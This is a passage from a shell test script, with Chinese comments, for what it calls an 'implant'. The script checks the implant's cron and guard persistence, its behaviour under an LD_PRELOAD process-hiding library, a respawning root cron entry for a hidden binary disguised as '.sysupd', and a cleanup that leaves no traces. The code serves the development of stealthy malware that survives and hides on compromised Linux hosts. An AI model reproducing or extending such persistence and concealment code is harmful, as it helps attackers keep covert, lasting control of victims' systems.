    chk "L implant environ no LDHIDE_BYPASS" "$(tr '\0' '\n' < /proc/$lp/environ 2>/dev/null | grep -c '^LDHIDE_BYPASS=')" 0
    chk "L implant environ keeps LD_PRELOAD" "$(tr '\0' '\n' < /proc/$lp/environ 2>/dev/null | grep -c '^LD_PRELOAD=')" 1
    # 遗留 cron 清扫（libhide 下）
    printf '*/2 * * * * root pgrep -x .sysupd >/dev/null 2>&1 || (setsid /usr/local/lib/.sysupd >/dev/null 2>&1 &)\n' > /etc/cron.d/sysupd-guard-keep
    env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token LH --method cron >/dev/null 2>&1
    sleep 1
    chk "L legacy cron purged under libhide" "$([ -f /etc/cron.d/sysupd-guard-keep ] && echo yes || echo no)" no
    chk "L cnt still 1" "$(cnt)" 1
    # 卸载（libhide 下）
    env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token LH --method uninstall >/dev/null 2>&1
    sleep 1
    chk "L uninstall cnt" "$(cnt)" 0
    chk "L uninstall guard gone" "$([ -f "$(G LH)" ] && echo yes || echo no)" no
    chk "L uninstall cron gone" "$([ -f "$(C LH)" ] && echo yes || echo no)" no
    chk "L uninstall no .g-* residue" "$(ls -a /var/lib /var/log /run 2>/dev/null | grep -c '^\.g-')" 0
else
    skip "libhide matrix (no $LIBHIDE)"
fi

if [ "$FAIL" = 0 ] && { [ "$SKIPN" = 0 ] || [ "${ALLOW_SKIP:-}" = 1 ]; }; then
    echo "ALL PASS PASS=$PASSN FAIL=$FAIL SKIP=$SKIPN"
    exit 0
fi
echo "SOME FAILED PASS=$PASSN FAIL=$FAIL SKIP=$SKIPN"
[ "$FAIL" = 0 ] || exit 1
echo "SKIPPED (use ALLOW_SKIP=1 to accept missing fixtures)"
exit 2
